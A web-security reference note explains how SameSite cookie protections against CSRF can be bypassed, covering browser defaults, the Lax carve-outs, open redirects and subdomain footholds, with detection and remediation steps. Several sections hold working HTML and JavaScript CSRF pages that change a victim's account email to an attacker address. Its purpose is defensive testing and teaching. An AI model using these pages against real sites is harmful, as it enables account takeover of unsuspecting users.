# SameSite Cookie Bypass

`SameSite` is a defence-in-depth control with a precisely specified set of carve-outs, and every practical bypass is an attacker moving their request into one of them.

> [!WARNING]
> The techniques below are for authorised security testing and defensive engineering only. Driving a victim's browser into issuing authenticated requests against a system you are not contracted to test is unauthorised access. Test against your own accounts, on hosts that are in scope.

The three attribute *values* and the basic CSRF model are already covered in [[Cross-site-Request-Forgery-(CSRF-XSRF)]]. This note is about what the values actually enforce at the specification level, where the defaults differ between browsers, and the five gadget classes that restore exploitability.

---

## Overview — what each value actually enforces

MDN defines the values against a single question: is this a *same-site* request?

| Value | Cookie is sent when… |
| --- | --- |
| `Strict` | The request originates from the same site that set the cookie. Nothing else — not even a top-level link click from another site. |
| `Lax` | Same-site requests, **plus** cross-site requests that satisfy *both*: the request is a **top-level navigation** (the address bar changes), and it uses a **safe** method. |
| `None` | All contexts, same-site and cross-site. The `Secure` attribute is mandatory alongside it. |

Two definitions do the heavy lifting:

- **"Safe" method** is the HTTP term: RFC 6265bis names `GET`, `HEAD`, `OPTIONS` and `TRACE`. `POST`, `PUT`, `PATCH` and `DELETE` are not safe.
- **"Same site"** is *not* same origin. RFC 6265bis defines a domain's **registrable domain** as "the domain's public suffix plus the label to its left" — so for `https://www.site.example` the public suffix is `example` and the registrable domain is `site.example`. Every host under `site.example` is same-site with every other, regardless of port, and (unless *schemeful* same-site is in force) regardless of scheme.

That second point is the single most important thing to internalise: **`SameSite=Strict` does not isolate `app.victim.example` from `blog.victim.example`.** It is a *site* boundary, not an origin boundary. The [[Same-Origin-Policy]] boundary and the SameSite boundary are different lines on the map.

RFC 6265bis says so directly in its own security considerations for `Lax`: it "provides reasonable defense in depth against CSRF attacks that rely on unsafe HTTP methods (like POST), but does not offer a robust defense against CSRF as a general category of attack", listing attacker-triggered top-level navigations and prerendering as ways to manufacture a qualifying request.

---

## Defaults differ by browser, and they have changed

State a SameSite behaviour without naming the browser and you will be wrong somewhere. The following is from MDN's browser-compatibility data for `Set-Cookie` (the `SameSite` feature and its sub-features):

| Behaviour | Chrome | Edge | Firefox | Safari |
| --- | --- | --- | --- | --- |
| `Strict` / `Lax` / `None` values understood | 51 / 51 / 67 | 16 / 16 / 16 | 60 / 60 / 60 | 12 / 12 / 13 |
| **Defaults to `Lax` when the attribute is absent** | **80** | **86** | Behind the `network.cookie.sameSite.laxByDefault` preference (since 69) — **not on by default in release builds** | **Not implemented** |
| `SameSite=None` rejected without `Secure` | 80 | 86 | 131 | Not implemented |
| **Schemeful** same-site (http vs https are different sites) | 91 | mirrors Chrome | Behind `network.cookie.sameSite.schemeful` (since 79) | Not implemented |

Reading that table correctly:

- **A cookie with no `SameSite` attribute is `Lax` in Chrome and Edge, and effectively `None` in release Firefox.** Testing a "protected by the default" assumption only in Chrome will produce a false negative.
- **Safari never implemented `Lax`-by-default** — but Safari has blocked cross-site cookies wholesale since WebKit's "Full Third-Party Cookie Blocking" shipped on 24 March 2020 (Safari 13.1 / iOS 13.4), which is *stricter* than `Lax` for subresource requests while still permitting top-level navigations to carry cookies. Different mechanism, overlapping effect; do not describe it as SameSite behaviour.
- **Schemeful same-site matters for gadget hunting.** In Chrome 91+, `http://victim.example` and `https://victim.example` are *different* sites; in browsers without it, an attacker with network position on the plaintext origin has a same-site foothold.

> [!IMPORTANT]
> Defaults are a moving target and vendors have reversed course before. Re-check MDN's compatibility table for `Set-Cookie` → `SameSite` at the time of your test rather than trusting any table — including this one — as current.

---

## The Lax carve-out: top-level GET navigation

Under `Lax`, a cross-site **top-level navigation using a safe method** carries the cookie. That is not a bug; it is the compatibility concession that made `Lax` deployable. It means any state-changing endpoint reachable by `GET` is still fully exploitable against a `Lax` cookie.

```html
<!doctype html>
<html>
  <head><title>Prize claim</title></head>
  <body>
    <!-- A cross-site TOP-LEVEL navigation with a safe method: Lax cookies ARE sent.
         An <img> or <iframe> to the same URL would be a subresource and would NOT
         carry the cookie. The distinction is top-level navigation, not GET. -->
    <script>
      window.location = 'https://victim.example/account/email?new=attacker@evil.example';
    </script>
  </body>
</html>
```

Variants that all produce a qualifying top-level navigation:

```html
<!-- 1. Link the victim clicks -->
<a href="https://victim.example/account/email?new=attacker@evil.example">Click to continue</a>

<!-- 2. Popup — one click anywhere on the page, none on the target link -->
<button onclick="window.open('https://victim.example/account/email?new=attacker@evil.example')">Play</button>

<!-- 3. Meta refresh -->
<meta http-equiv="refresh" content="0;url=https://victim.example/account/email?new=attacker@evil.example">

<!-- 4. Form with a safe method, targeting a new window -->
<form action="https://victim.example/account/email" method="GET" target="_blank" id="f">
  <input type="hidden" name="new" value="attacker@evil.example">
</form>
<script>document.getElementById('f').submit();</script>
```

RFC 6265bis explicitly flags the popup route: attackers "can still pop up new windows or trigger top-level navigations in order to create a 'same-site' request … which is only a speedbump along the road to exploitation".

The victim sees the navigation, which is the practical limit — this is loud. Attackers reduce the visibility by navigating a popup, by navigating away again immediately, or by chaining through a page that renders normally afterwards.

Under `Strict`, none of the above works: a top-level navigation from a cross-site document does not carry the cookie.

---

## Gadget 1 — Lax-allowing-unsafe (the "two-minute" window)

RFC 6265bis §5.6.7.2 specifies an optional compatibility mode called **"Lax-allowing-unsafe"**, which "allows cookies to be sent with a cross-site HTTP request if and only if it is a top-level request, **regardless of request method**". In other words, it turns a cross-site top-level `POST` into a cookie-bearing request.

Three constraints from the specification text, all of which matter operationally:

1. It is **not** a value of the `SameSite` attribute. User agents "MAY apply 'Lax-allowing-unsafe' enforcement **only** to cookies that did not explicitly specify a SameSite attribute". A cookie that literally says `SameSite=Lax` is out of scope.
2. Agents "SHOULD restrict the enforcement to cookies which were created recently. Deployment experience has shown a cookie age of **2 minutes or less** to be a reasonable limit."
3. The spec frames it as "a temporary, transitional measure to ease adoption of 'Lax' enforcement by default".

Chromium's own SameSite FAQ describes exactly this behaviour — "a cookie that is at most 2 minutes old will be sent on a top-level cross-site POST request" — introduced as a Chrome 80 compatibility measure for SSO flows that expect a CSRF token on a cross-site POST, and states plainly: "This is purely a temporary solution and will be removed in the future."

> [!NOTE]
> Chromium has described the Lax+POST intervention as temporary since Chrome 80 and has not committed to a removal milestone in the material cited here. Do not assert in a report that it is still present or already gone — **test it**, on the browser build in scope, and record the version you tested.

Testing it is straightforward:

```html
<!doctype html>
<html>
  <body>
    <!-- Step 1: force a fresh Set-Cookie by driving the victim through login or
         a session-refreshing endpoint in a popup. -->
    <script>
      const w = window.open('https://victim.example/login', 'v', 'width=500,height=600');

      // Step 2: within the 2-minute window, cross-site top-level POST.
      setTimeout(() => document.getElementById('x').submit(), 5000);
    </script>

    <form id="x" action="https://victim.example/account/email" method="POST" target="v">
      <input type="hidden" name="new" value="attacker@evil.example">
    </form>
  </body>
</html>
```

If the request is accepted, the target's session cookie is being sent on a cross-site top-level POST — which means it carries **no explicit `SameSite` attribute**, and the finding to report is the missing attribute, not the browser intervention.

---

## Gadget 2 — same-site open redirect

If the exploit request can be made to *originate* from the victim's own site, it is same-site by definition and every `SameSite` value is satisfied — including `Strict`.

An [[Unvalidated-Redirects|open redirect]] on any host in the registrable domain is the classic primitive. The browser's site-for-cookies is computed on the redirect hop, so the final request to the sensitive endpoint is same-site:

```html
<!doctype html>
<html>
  <body>
    <!-- The attacker page navigates to a VICTIM-hosted redirector.
         The subsequent hop to /account/email is same-site, so even a
         SameSite=Strict cookie is attached. -->
    <script>
      window.location =
        'https://victim.example/go?next=' +
        encodeURIComponent('/account/email?new=attacker@evil.example');
    </script>
  </body>
</html>
```

Watch the method carefully: RFC 6265bis notes that "a request's method may be changed from POST to GET for some redirects … in these cases, a request's 'safe'ness is determined based on the method of the current redirect hop". A `302` that downgrades `POST` to `GET` can therefore *help* the attacker under `Lax`, by turning an unsafe request into a safe one.

Redirect gadgets worth hunting for on the target site:

- `?next=` / `?returnUrl=` / `?redirect_uri=` parameters on login, logout and OAuth endpoints.
- Path-relative redirects that accept a protocol-relative or absolute value.
- `Location` headers built from the `Host` header — see [[HTTP-Host-Header-Attacks]].

See [[Open-Redirect-Payload]] for the payload catalogue used to test these.

---

## Gadget 3 — sibling and subdomain compromise

Because the boundary is the registrable domain, *any* controllable host under it is a same-site launch pad. A single reflected [[Cross-Site-Scripting(XSS)]] on `blog.victim.example`, a subdomain takeover of an abandoned CNAME, or a user-content host serving HTML gives the attacker a same-site origin from which to issue requests that satisfy `Strict`.

```javascript
// Executing on https://blog.victim.example (via XSS or takeover).
// This is a SAME-SITE request: SameSite=Strict cookies are attached.
// Note that it is still CROSS-ORIGIN, so the response cannot be read
// without a permissive CORS policy — but a blind CSRF needs no response.
fetch('https://app.victim.example/account/email', {
  method: 'POST',
  credentials: 'include',
  headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
  body: 'new=attacker@evil.example',
  mode: 'no-cors'
});
```

The same foothold also plants cookies for the whole registrable domain, which is the precondition for the naive double-submit bypass in [[CSRF-Token-Flaws]].

Where **schemeful** same-site is *not* enforced (release Firefox by default, Safari, and Chrome before 91), an attacker with network position can serve content from `http://victim.example` and be same-site with `https://victim.example`. Where it *is* enforced, that path closes.

---

## Gadget 4 — client-side gadgets on the victim origin

Any primitive that lets the attacker cause a request *from a page already loaded on the target site* defeats SameSite entirely, because the request never leaves the site.

- **DOM XSS** — see [[DOM-Based-Cross-Site-Scripting]]. Script on the origin can issue the request directly, read the anti-CSRF token out of the DOM, and read the response.
- **`postMessage` handlers** that take a URL or a request description from an untrusted sender and act on it — see [[postMessage-Vulnerabilities]].
- **Client-side path traversal**, where an attacker-influenced path fragment redirects a same-origin `fetch()` to a different, sensitive endpoint — see [[Client-Side-Path-Traversal]].
- **Injected markup without script**, such as an HTML injection that plants a `<form>` or an `<img>` whose request is same-site — see [[HTML-Injection-Vulnerability]].

This class is why "we set `SameSite=Strict`" is never a valid response to an XSS report.

---

## Gadget 5 — cookies the site did not mark

Real applications rarely mark *every* cookie. Common misses:

- A **separate cookie** carries the authorisation the endpoint actually checks — a "remember me" token, an API key cookie, an SSO artifact — while only the primary session cookie is marked `Strict`.
- The attribute is set on the login response but **not on session-refresh or token-rotation**, so the cookie is silently rewritten without it. A **load balancer, WAF or reverse proxy** that re-issues `Set-Cookie` can drop it the same way, as can any cookie set from JavaScript via `document.cookie`.
- The application needs `SameSite=None` for one embedded widget or legacy SSO integration and applies it globally.

Enumerate every cookie the endpoint actually depends on, not just the one named `session`.

---

## Impact

| Scenario | Cookie configuration | Exploitability |
| --- | --- | --- |
| State change reachable by `GET` | `Lax` (explicit or default) | Full CSRF via top-level navigation; victim sees a page change |
| Cross-site top-level `POST` | No `SameSite` attribute, cookie under ~2 min old, browser applying Lax-allowing-unsafe | Full CSRF on the classic auto-submit form |
| Any state change | `Lax` or `Strict` + same-site open redirect | Full CSRF; SameSite contributes nothing |
| Any state change | `Lax` or `Strict` + XSS/takeover on any sibling host | Full CSRF, plus cookie planting for double-submit bypass |
| Any state change | Any value + XSS on the target origin | Full CSRF *and* response reading; token defences also fall |
| Any state change | Auxiliary auth cookie unmarked | Full CSRF; the marked session cookie is irrelevant |
| Any state change | `None; Secure` (widget/SSO compatibility) | No SameSite protection at all; token is the only control |

SameSite reduces the population of exploitable CSRF but does not close the class. Report a missing anti-CSRF token as a finding on its own merits even where `SameSite=Lax` is in place, and say which browsers the mitigating factor applies to.

---

## Detection

**Step 1 — enumerate the attributes actually served.**

```bash
command -v curl && curl --version | head -1
```

```bash
# Every Set-Cookie on the login response, with attributes intact.
curl -s -i -X POST 'https://victim.example/login' \
     --data 'user=tester&pass=REDACTED' | grep -i '^set-cookie:'

# Then compare login, session-refresh and post-MFA responses — the attribute
# is often present on one and silently missing on another.
for p in /login /session/refresh /mfa/verify; do
  printf '\n=== %s ===\n' "$p"
  curl -s -i "https://victim.example$p" | grep -i '^set-cookie:'
done
```

Flag any cookie whose `Set-Cookie` has **no** `SameSite` token at all (that is the Lax-allowing-unsafe candidate), any `SameSite=None` without `Secure`, and any cookie set over plaintext.

**Step 2 — check what the browser actually stored.** Attribute parsing is browser-specific, and a proxy view is not authoritative. In Chrome DevTools: **Application → Storage → Cookies**, which shows a `SameSite` column, and **Network → the request → Cookies** tab, which shows cookies that were *excluded* from a request and why. Firefox: **Storage → Cookies**, plus the console warnings emitted for SameSite issues.

**Step 3 — build the matrix.** For each state-changing endpoint, from a genuinely cross-site attacker origin, test:

| Vector | Expected under `Lax` | Expected under `Strict` |
| --- | --- | --- |
| `<img src>` subresource GET | Blocked | Blocked |
| Top-level `location =` GET | **Sent** | Blocked |
| Auto-submitting cross-site `POST` form | Blocked (unless Lax-allowing-unsafe applies) | Blocked |
| Same-site redirect → target | Sent | **Sent** |
| Request from a sibling subdomain | Sent | **Sent** |

Run the matrix in **at least Chrome and Firefox**, and Safari if it is in scope. Record browser and version in the report — a result that holds only in one engine is a browser-specific finding, not a universal one.

**Step 4 — hunt the gadgets.** Enumerate subdomains, then test every one for open redirects and XSS. A `Strict` cookie plus one forgotten subdomain is functionally an unprotected endpoint.

**Step 5 — grep the codebase.**

```bash
# PHP: cookies set without the samesite option
grep -rn "setcookie(\|session_set_cookie_params(" --include='*.php' . | grep -vi 'samesite'

# Node/Express: res.cookie without sameSite
grep -rn "res\.cookie(" --include='*.js' --include='*.ts' . | grep -vi 'samesite'

# Anything setting cookies from the client, where the attribute is easy to lose
grep -rn "document\.cookie\s*=" --include='*.js' --include='*.ts' .
```

---

## Remediation

**Do not treat `SameSite` as the CSRF control.** OWASP's cheat sheet states that "SameSite is useful as a defense-in-depth control but it does not replace a proper CSRF defense in most deployments", precisely because `Lax` blocks only unsafe methods and the attribute is scoped to registrable domains rather than origins. Ship a synchroniser token — see [[CSRF-Token-Flaws]] — and layer SameSite underneath it.

**Set the attribute explicitly on every cookie.** Relying on a browser default means relying on behaviour that differs between engines and has changed before.

```php
<?php
// Explicit on every attribute — never rely on the browser default.
session_set_cookie_params([
    'lifetime' => 0,
    'path'     => '/',
    'domain'   => '',        // host-only: do NOT share with sibling subdomains
    'secure'   => true,
    'httponly' => true,
    'samesite' => 'Strict',  // 'Lax' only if cross-site entry links are required
]);
session_start();
```

```javascript
// Express — set it on the session cookie and on every auxiliary auth cookie.
app.use(session({
  name: '__Host-sid',
  secret: process.env.SESSION_SECRET,
  cookie: {
    httpOnly: true,
    secure:   true,
    sameSite: 'strict',
    path:     '/'          // required by the __Host- prefix
    // no `domain` — host-only, so a sibling subdomain cannot overwrite it
  }
}));
```

**Adopt the split-cookie pattern where `Strict` breaks entry links.** RFC 6265bis recommends exactly this: "a session management system that relies on not one, but two cookies: one conceptually granting 'read' access, another granting 'write' access. The latter could be marked as `SameSite=Strict`, and its absence would prompt a reauthentication step before executing any non-idempotent action." This gives you `Strict`-grade CSRF resistance without the confusing 404-on-emailed-link problem.

**Use the `__Host-` prefix** on session and CSRF cookies. It forces `Secure`, `Path=/` and no `Domain`, which locks the cookie to a single host and stops a compromised sibling subdomain from overwriting it — see [[Cookie-Attributes]].

**Close the gadgets, since they are what actually defeat the control:**

- Make state-changing endpoints unreachable by `GET`/`HEAD`, and disable method-override features.
- Eliminate open redirects, or restrict them to a server-side allowlist of paths — [[Unvalidated-Redirects]].
- Treat every subdomain as part of the session's trust boundary: inventory them, kill dangling DNS records, and host user content on a separate registrable domain so it is genuinely cross-site.
- Add **Fetch Metadata** as a second, origin-accurate signal: reject unsafe requests where `Sec-Fetch-Site: cross-site` (Chrome 76+, Firefox 90+, Safari 16.4+ per MDN). Being a *header* rather than a cookie attribute, it is not subject to the registrable-domain carve-out — `Sec-Fetch-Site: same-site` still tells you a sibling host sent the request.
- Serve `Strict-Transport-Security`, so the plaintext origin cannot be used as a same-site foothold in engines without schemeful same-site.

---

## References

- MDN — *Set-Cookie* (SameSite values, the permissive Lax default and the two-minute note): <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie>
- MDN browser-compat-data — `Set-Cookie` → `SameSite` (`Lax_default`, `none_requires_secure`, `schemeful` support tables): <https://github.com/mdn/browser-compat-data>
- IETF — *Cookies: HTTP State Management Mechanism* (RFC 6265bis draft), §5.6.7.1 "Strict and Lax enforcement", §5.6.7.2 "Lax-Allowing-Unsafe enforcement", §8.8 "SameSite Cookies": <https://datatracker.ietf.org/doc/draft-ietf-httpbis-rfc6265bis/>
- Chromium — *SameSite FAQ* (Lax+POST two-minute intervention, described as temporary): <https://www.chromium.org/updates/same-site/faq/>
- Chromium — *SameSite Updates*: <https://www.chromium.org/updates/same-site/>
- WebKit — *Full Third-Party Cookie Blocking and More*, 24 March 2020: <https://webkit.org/blog/10218/full-third-party-cookie-blocking-and-more/>
- OWASP — *Cross-Site Request Forgery Prevention Cheat Sheet*: <https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html>

---

## Related

- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — the base attack and the attribute values this note dissects.
- [[CSRF-Token-Flaws]] — the token defence that SameSite layers under, and the ways it fails independently.
- [[CSRF-in-JSON-and-CORS-Contexts]] — how the same gadgets apply when the target is a JSON API.
- [[Cookie-Attributes]] — `Secure`, `HttpOnly`, `Domain`, `Path` and the `__Host-` prefix that pins a cookie to one host.
- [[Same-Origin-Policy]] — the origin boundary, which is strictly tighter than the site boundary SameSite uses.
- [[Unvalidated-Redirects]] — the same-site redirect gadget that neutralises even `SameSite=Strict`.
- [[Open-Redirect-Payload]] — payload catalogue for probing redirect parameters on the target site.
- [[DOM-Based-Cross-Site-Scripting]] — a client-side gadget on the victim origin defeats SameSite entirely.
- [[HTTP-Host-Header-Attacks]] — `Location` headers built from the `Host` header are a redirect gadget source.
- [[Session-Management/Session-Management|Session Management]] — the split read/write cookie pattern belongs to the session design, not the cookie header alone.
